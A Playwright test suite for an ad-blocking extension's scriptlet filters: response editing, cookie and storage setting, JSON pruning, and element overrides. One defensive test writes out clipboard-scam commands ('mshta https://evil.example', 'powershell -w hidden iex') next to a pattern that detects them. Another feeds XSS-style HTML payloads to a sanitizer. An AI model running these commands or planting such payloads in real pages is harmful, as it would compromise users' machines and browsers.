// What scriptlet filters do in a real page: uBlock Origin calls that
// `src/engine/scriptlet-calls.ts` rewrites for the bundled scriptlets, and Velum's
// own scriptlets. The generated code runs from a throwaway extension, at the same
// moment and in the same world as Velum runs it, with nothing else on the page.
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { chromium, expect, test, type BrowserContext, type Page } from '@playwright/test';
import { collectScriptlet, emitScriptletFiles, emptyScriptletSet, scriptletFunction } from '../../scripts/lib/scriptlets';

let server: Server;
let origin: string;
let html = '';
let headers: Record<string, string> = {};
let context: BrowserContext | undefined;
let extension = '';

const PLAYER = JSON.stringify({ adPlacements: [1], adSlots: [2], video: 'v', mode: '1', nested: { ads: { id: 7 } } });

/** One JSON object per line, with both kinds of line end and a line that is no JSON. */
const LINES = '{"data":{"category":"SPONSORED","node":{"ad":1}}}\r\n{"data":{"category":"POST","node":{"id":2}}}\nnot json\n';

test.beforeAll(async () => {
  server = createServer((req, res) => {
    if (/lines$/.test(req.url!)) return void res.writeHead(200, { 'content-type': 'text/plain' }).end(LINES);
    if (/^\/(?:player|other)/.test(req.url!)) return void res.writeHead(200, { 'content-type': 'application/json' }).end(PLAYER);
    // The favicon, among others, must not bring the page's headers (and cookies) back.
    if (req.url !== '/page') return void res.writeHead(404).end();
    res.writeHead(200, { 'content-type': 'text/html', ...headers }).end(`<!doctype html><html><body>${html}</body></html>`);
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  origin = `http://site.localhost:${(server.address() as AddressInfo).port}`;
});
test.afterAll(() => new Promise<void>((resolve) => server.close(() => resolve())));
test.afterEach(async () => {
  await context?.close();
  if (extension) await rm(extension, { recursive: true, force: true });
  context = undefined;
  extension = '';
});

/** Opens a page with these scriptlet filters applied, as a trusted list's. */
async function open(filters: string[], body = '', extraHeaders: Record<string, string> = {}): Promise<Page> {
  const set = emptyScriptletSet();
  for (const f of filters) collectScriptlet(set, 'site.localhost', '##', `+js(${f})`, true);
  expect(set.skipped).toEqual({ unsupported: 0, untrusted: 0, invalid: 0 });
  const { files } = emitScriptletFiles('ads-test', set, new Map());
  extension = await mkdtemp(path.join(tmpdir(), 'velum-scriptlets-'));
  await Promise.all(files.map((f, i) => writeFile(path.join(extension, `${i}.js`), f.code)));
  const manifest = {
    manifest_version: 3,
    name: 'Scriptlet calls',
    version: '1',
    content_scripts: [{ matches: ['http://*/*'], js: files.map((_, i) => `${i}.js`), run_at: 'document_start', world: 'MAIN' }],
  };
  await writeFile(path.join(extension, 'manifest.json'), JSON.stringify(manifest));
  context = await chromium.launchPersistentContext('', {
    channel: 'chromium',
    headless: true,
    args: [`--disable-extensions-except=${extension}`, `--load-extension=${extension}`],
  });
  html = body;
  headers = extraHeaders;
  const page = await context.newPage();
  await page.goto(`${origin}/page`);
  return page;
}

const getJson = (page: Page, url: string) => page.evaluate((u) => fetch(u).then((r) => r.json()), url);

/** One XMLHttpRequest, read the way pages do; `null` when it never finishes. */
const xhr = (page: Page, url: string, type: XMLHttpRequestResponseType = '') =>
  page.evaluate(
    ([u, t]) =>
      new Promise<{ status: number; response: unknown; text: string | null; type: string | null } | null>((resolve) => {
        const x = new XMLHttpRequest();
        x.open('GET', u!);
        x.responseType = t as XMLHttpRequestResponseType;
        x.onload = () =>
          resolve({
            status: x.status,
            response: x.response,
            text: t ? null : x.responseText,
            type: x.getResponseHeader('content-type'),
          });
        x.send();
        setTimeout(() => resolve(null), 3000);
      }),
    [url, type],
  );

test('changes the text of inline scripts before they run', async () => {
  const page = await open(
    [
      'rpnt, script, "adsEnabled = true", "adsEnabled = false", condition, player',
      'rpnt, script, /count = \\d+/, count = 0, sedCount, 1',
      'rmnt, script, showWall, excludes, keepMe',
    ],
    `<script>window.adsEnabled = true; /* player */</script>
     <script>window.otherAds = 1; adsEnabled2 = true;</script>
     <script>window.count = 5</script>
     <script>window.second = 1; window.count2 = 1; count = 9</script>
     <script>window.wall = 'showWall'</script>
     <script>window.kept = 'showWall keepMe'</script>`,
  );
  expect(
    await page.evaluate(() => {
      const w = window as unknown as Record<string, unknown>;
      return [w.adsEnabled, w.adsEnabled2, w.count, w.wall, w.kept];
    }),
  ).toEqual([false, true, 9, undefined, 'showWall keepMe']);
});

test('changes inline scripts on pages that enforce Trusted Types', async () => {
  const page = await open(['rpnt, script, wall = 1, wall = 0'], '<script>window.wall = 1</script>', {
    'content-security-policy': "require-trusted-types-for 'script'",
  });
  expect(await page.evaluate(() => (window as unknown as { wall: number }).wall)).toBe(0);
});

test('stops watching once the page has loaded, unless told to stay', async () => {
  const page = await open(['rpnt, p, late ad, gone, stay, 1', 'rpnt, b, late ad, gone'], '<p>late ad</p><b>late ad</b>');
  const texts = () => page.evaluate(() => [...document.querySelectorAll('p, b')].map((el) => el.textContent));
  expect(await texts()).toEqual(['gone', 'gone']);
  await page.evaluate(() => document.body.insertAdjacentHTML('beforeend', '<p>late ad</p><b>late ad</b>'));
  expect(await texts()).toEqual(['gone', 'gone', 'gone', 'late ad']);
});

test('edits answers to fetch, only for the named address', async () => {
  const page = await open([
    `trusted-rpfr, '"adPlacements"', '"no_ads"', player?`,
    'json-prune-fetch-response, nested.ads, , propsToMatch, /player',
    'trusted-json-edit-fetch-response, .mode="0", propsToMatch, /player',
  ]);
  const player = await getJson(page, '/player?id=1');
  expect(player).toEqual({ no_ads: [1], adSlots: [2], video: 'v', mode: '0', nested: {} });
  expect(await getJson(page, '/other')).toEqual(JSON.parse(PLAYER));
});

test('edits answers to XMLHttpRequest and leaves other response types alone', async () => {
  const page = await open([`trusted-replace-xhr-response, '"adPlacements"', '"no_ads"', /\\/player/`]);
  const text = await xhr(page, '/player?id=1');
  expect(text).toMatchObject({ status: 200, type: 'application/json' });
  expect(text!.text).toBe(PLAYER.replace('adPlacements', 'no_ads'));
  expect(text!.response).toBe(text!.text);
  // The page asked for an object: it must still get one.
  expect((await xhr(page, '/player?id=1', 'json'))?.response).toEqual(JSON.parse(PLAYER));
  expect((await xhr(page, '/other'))?.text).toBe(PLAYER);
});

test('prunes JSON answers to XMLHttpRequest for the named address', async () => {
  const page = await open(['json-prune-xhr-response, nested.ads adSlots, , propsToMatch, /player']);
  expect(JSON.parse((await xhr(page, '/player'))!.text!)).toEqual({ adPlacements: [1], video: 'v', mode: '1', nested: {} });
  expect((await xhr(page, '/player', 'json'))?.response).toEqual({ adPlacements: [1], video: 'v', mode: '1', nested: {} });
  expect((await xhr(page, '/other'))?.text).toBe(PLAYER);
});

test('sets values, storage and cookies as trusted filters ask', async () => {
  const page = await open([
    'trusted-set, velumText, json:"visible"',
    'trusted-set, velumObject, json:{"ads":[1]}',
    'trusted-set, velumFunction, noopFunc',
    'trusted-json-edit, ..showAds=false',
    'trusted-set-local-storage-item, closed, $now$',
    'trusted-set-cookie, seen, yes',
    'trusted-set-attr, #slot, data-status, filled',
  ], '<div id="slot"></div>');
  await expect(page.locator('#slot')).toHaveAttribute('data-status', 'filled');
  const got = await page.evaluate(() => {
    const w = window as unknown as Record<string, unknown>;
    return {
      text: w.velumText,
      object: w.velumObject,
      fn: typeof w.velumFunction,
      json: JSON.parse('{"a":{"showAds":true}}') as unknown,
      closed: Number(localStorage.getItem('closed')) > 1e12,
      cookie: document.cookie,
    };
  });
  expect(got).toEqual({
    text: 'visible',
    object: { ads: [1] },
    fn: 'function',
    json: { a: { showAds: false } },
    closed: true,
    cookie: 'seen=yes',
  });
});

test('deletes a cookie a trusted filter expires at once', async () => {
  const page = await open(['trusted-set-cookie, _track.id, , 0'], '', { 'set-cookie': '_track.id=1; path=/' });
  expect(await page.evaluate(() => document.cookie)).toBe('');
});

test('changes arguments and stops calls', async () => {
  const page = await open([
    'trusted-replace-argument, document.getElementById, 0, json:"real", condition, /^bait$/',
    'trusted-replace-argument, eval, 0, repl:/ads=true/ads=false/',
    `trusted-suppress-native-method, Storage.prototype.setItem, '"adCount"'`,
    'trusted-replace-outbound-text, atob, secret, public',
    'trusted-prevent-xhr, adsbygoogle, loaded',
  ], '<div id="real"></div><div id="bait"></div>');
  const got = await page.evaluate(() => {
    localStorage.setItem('adCount', '1');
    localStorage.setItem('theme', 'dark');
    return {
      element: document.getElementById('bait')!.id,
      // eslint-disable-next-line no-eval
      evaluated: (0, eval)('var ads=true; ads') as boolean,
      stored: [localStorage.getItem('adCount'), localStorage.getItem('theme')],
      decoded: atob(btoa('a secret')),
    };
  });
  expect(got).toEqual({ element: 'real', evaluated: false, stored: [null, 'dark'], decoded: 'a public' });
  expect((await xhr(page, '/adsbygoogle.js'))?.text).toBe('loaded');
});

test('keeps AdGuard’s own arguments in uBlock Origin syntax', async () => {
  const page = await open(
    ['set-cookie, asked, 1, /, site.localhost', 'remove-node-text, #text, ad text, .box', 'set, velumRandom, 1, as, function'],
    '<p class="box">ad text</p><p>ad text</p>',
  );
  await expect(page.locator('p').first()).toHaveText('');
  await expect(page.locator('p').nth(1)).toHaveText('ad text');
  expect(await page.evaluate(() => (window as unknown as { velumRandom: () => number }).velumRandom())).toBe(1);
});

test('clicks a button', async () => {
  const page = await open(['trusted-click-element, #next'], '<button id="next" onclick="this.textContent = \'clicked\'">Next</button>');
  await expect(page.locator('#next')).toHaveText('clicked');
});

test('keeps commands of “paste this” scams out of the clipboard and says so', async () => {
  const page = await open(
    ['prevent-clipboard-write, /^(mshta|powershell) /mi, domAlert, Beware, excludeMatches, /Maintainer/'],
    '<textarea id="field">mshta https://evil.example</textarea><p id="text">Plain text</p>',
    { 'content-security-policy': "require-trusted-types-for 'script'; style-src 'none'" },
  );
  await context!.grantPermissions(['clipboard-read', 'clipboard-write'], { origin });
  const clipboard = () => page.evaluate(() => navigator.clipboard.readText());
  const notice = page.locator('velum-notice');

  await page.evaluate(() => navigator.clipboard.writeText('npm install velum'));
  expect(await clipboard()).toBe('npm install velum');
  await expect(notice).toHaveCount(0);

  // Every way a page can write.
  await page.evaluate(() => navigator.clipboard.writeText('  powershell -w hidden iex'));
  await expect(notice).toBeVisible();
  await page.evaluate(() =>
    navigator.clipboard.write([new ClipboardItem({ 'text/plain': new Blob(['mshta https://evil.example'], { type: 'text/plain' }) })]),
  );
  await page.evaluate(() => {
    document.querySelector('textarea')!.select();
    document.execCommand('copy');
  });
  await page.evaluate(() => {
    getSelection()!.selectAllChildren(document.getElementById('text')!);
    document.addEventListener('copy', (e) => {
      e.preventDefault();
      e.clipboardData!.setData('text/plain', 'mshta https://evil.example');
    }, { once: true });
    document.execCommand('copy');
  });
  expect(await clipboard()).not.toContain('evil');
  // One notice at a time, styled in spite of the page's CSP.
  await expect(notice).toHaveCount(1);
  expect((await notice.boundingBox())!.width).toBeGreaterThan(200);

  await page.evaluate(() => navigator.clipboard.writeText('powershell # Maintainer notes'));
  expect(await clipboard()).toBe('powershell # Maintainer notes');
  await page.evaluate(() =>
    navigator.clipboard.write([new ClipboardItem({ 'text/plain': Promise.resolve(new Blob(['fine'], { type: 'text/plain' })) })]),
  );
  expect(await clipboard()).toBe('fine');
});

test('reads and takes out the marks of the YouTube filters', async () => {
  // The filters of “uBlock filters – Quick fixes” for www.youtube.com, as written there.
  const inbound = (query: string) => `trusted-edit-inbound-object, JSON.stringify, 0, ${query}`;
  const page = await open([
    inbound('[?.attestationRequest][?.context.client.userAgent*="channel"].context.client[?.clientName=="WEB"]+={"clientScreen":"CHANNEL"}'),
    inbound('[?.attestationRequest][?.context.client.userAgent*="oaeb"]+={"params":"oAEBogYBLg"}'),
    inbound('[?.attestationRequest][?.context.client.userAgent*="eafg"]+={"params":"eAFgAQ"}'),
    inbound(
      '[?.attestationRequest][?.context.client.userAgent=/channel|oaeb|eafg|yaf4/].playbackContext.contentPlaybackContext.referer=repl({"regex":"(?:#reloadxhr)?$"\\,"replacement":"#reloadxhr"})',
    ),
    inbound('[?.createCommentParams].context.client.userAgent=repl({"regex":"/; (channel|oaeb|eafg|yaf4)\\b/"\\,"replacement":""})'),
  ]);
  const sent = await page.evaluate(() => {
    const request = (mark: string, extra: object) => ({
      context: { client: { clientName: 'WEB', userAgent: `Mozilla/5.0 (X11; ${mark}) Chrome` } },
      playbackContext: { contentPlaybackContext: { referer: 'https://www.youtube.com/' } },
      ...extra,
    });
    const player = { attestationRequest: {} };
    const original = request('channel', player);
    return {
      sent: [original, request('oaeb', player), request('eafg', player), request('x', player), request('channel', {})].map((r) => {
        const { context, playbackContext, params } = JSON.parse(JSON.stringify(r)) as ReturnType<typeof request> & { params?: string };
        return [(context.client as { clientScreen?: string }).clientScreen, params, playbackContext.contentPlaybackContext.referer.split('/')[3]];
      }),
      untouched: 'clientScreen' in original.context.client,
      native: [JSON.stringify.toString(), Function.prototype.toString.toString(), JSON.stringify({ f: 1 }, null, 1)],
    };
  });
  expect(sent.sent).toEqual([
    ['CHANNEL', undefined, '#reloadxhr'],
    [undefined, 'oAEBogYBLg', '#reloadxhr'],
    [undefined, 'eAFgAQ', '#reloadxhr'],
    [undefined, undefined, ''],
    [undefined, undefined, ''],
  ]);
  // The page's own object stays as it was, and the function reads like the browser's.
  expect(sent.untouched).toBe(false);
  expect(sent.native).toEqual(['function stringify() { [native code] }', 'function toString() { [native code] }', '{\n "f": 1\n}']);
});

test('takes ads out of parsed JSON and of answers with one object per line', async () => {
  const page = await open([
    "json-edit, ..nodes.*[?.sponsored_data], matches, '/^.{40,}/'",
    'json-edit, .blocks.*[?..resource^="nc-ad"]',
    'jsonl-edit-xhr-response, .data[?.category=="SPONSORED"].node, propsToMatch, /lines',
  ]);
  expect(
    await page.evaluate(() => [
      JSON.parse('{"data":{"nodes":[{"id":1},{"id":2,"sponsored_data":{}},{"id":3}]}}'),
      JSON.parse('{"nodes":[{"sponsored_data":{}}]}'),
      JSON.parse('{"blocks":[{"a":{"resource":"nc-ad/1"}},{"a":{"resource":"post"}}]}'),
      JSON.parse('null'),
    ]),
  ).toEqual([
    { data: { nodes: [{ id: 1 }, { id: 3 }] } },
    { nodes: [{ sponsored_data: {} }] },
    { blocks: [{ a: { resource: 'post' } }] },
    null,
  ]);
  expect((await xhr(page, '/lines'))!.text).toBe(LINES.replace('"node":{"ad":1}', '').replace('"SPONSORED",', '"SPONSORED"'));
  expect((await xhr(page, '/other-lines'))!.text).toBe(LINES);
});

test('gives frames a page adds the functions of the page', async () => {
  const page = await open([
    'trusted-prevent-dom-bypass, Node.prototype.appendChild, fetch JSON.parse',
    'trusted-prevent-dom-bypass, Element.prototype.append',
  ]);
  expect(
    await page.evaluate(() => {
      const frame = document.createElement('iframe');
      const inFragment = document.createDocumentFragment();
      const nested = document.createElement('div');
      nested.innerHTML = '<p><iframe></iframe></p>';
      inFragment.appendChild(nested);
      document.body.appendChild(frame);
      document.body.appendChild(inFragment);
      const theirs = [frame, nested.querySelector('iframe')!].map((f) => f.contentWindow as unknown as typeof window);
      const whole = document.createElement('iframe');
      document.body.append(whole, 'text');
      return [
        ...theirs.map((w) => w.fetch === fetch && w.JSON.parse === JSON.parse),
        theirs[0]!.JSON.stringify === JSON.stringify,
        whole.contentWindow === window,
        frame.contentWindow === window,
      ];
    }),
  ).toEqual([true, true, false, true, false]);
});

test('stops methods on the elements a filter names', async () => {
  const page = await open(
    [
      'trusted-override-element-method, HTMLElement.prototype.click, area\\, a[target]:not([target="_self"])',
      'trusted-override-element-method, HTMLFormElement.prototype.submit, form[target], throw',
    ],
    '<a id="ad" target="_blank">ad</a><a id="own" target="_self">own</a><form target="_blank"></form>',
  );
  expect(
    await page.evaluate(() => {
      const clicked: string[] = [];
      document.addEventListener('click', (e) => clicked.push((e.target as Element).id));
      document.getElementById('ad')!.click();
      document.getElementById('own')!.click();
      let error = '';
      try {
        document.forms[0]!.submit();
      } catch (e) {
        error = (e as Error).name;
      }
      return [clicked, error, HTMLElement.prototype.click.toString()];
    }),
  ).toEqual([['own'], 'ReferenceError', 'function click() { [native code] }']);
});

for (const csp of ['', "require-trusted-types-for 'script'"])
  test(`adds elements a page looks for${csp ? ', on pages that enforce Trusted Types' : ''}`, async () => {
    const page = await open(
      [
        'trusted-create-html, .slot, <b class="ad">x</b><i></i>, , limit, 2',
        'trusted-create-html, #late, <u></u>',
        'trusted-create-html, body, <s></s>, 300',
      ],
      '<div class="slot"></div><div class="slot"></div><div class="slot"></div>',
      csp ? { 'content-security-policy': csp } : {},
    );
    const count = (selector: string) => page.locator(selector).count();
    expect([await count('.slot > b.ad + i'), await count('#late > u')]).toEqual([2, 0]);
    await page.evaluate(() => document.querySelector('.slot:last-child, .slot')!.setAttribute('id', 'late'));
    await expect(page.locator('#late > u')).toHaveCount(1);
    await expect(page.locator('body > s')).toHaveCount(0);
  });

test('never adds HTML with a script in it, however the call arrives', async () => {
  const page = await open(['trusted-create-html, body, <b></b>']);
  const source = scriptletFunction('ubo-trusted-create-html')!.source;
  expect(
    await page.evaluate((code) => {
      const run = new Function(`${code}; return velumCreateHtml;`)() as (source: object, args: string[]) => void;
      const bad = ['<img src="x" onerror="window.ran=1">', '<p><script>1</script></p>', '<a href="java\nscript:1">x</a>', '<iframe srcdoc="x"></iframe>', '<iframe src="data:text/html,x"></iframe>'];
      for (const html of bad) run({}, ['body', html]);
      return [document.querySelectorAll('img, script, a, iframe').length, 'ran' in window, document.querySelectorAll('b').length];
    }, source),
  ).toEqual([0, false, 1]);
});
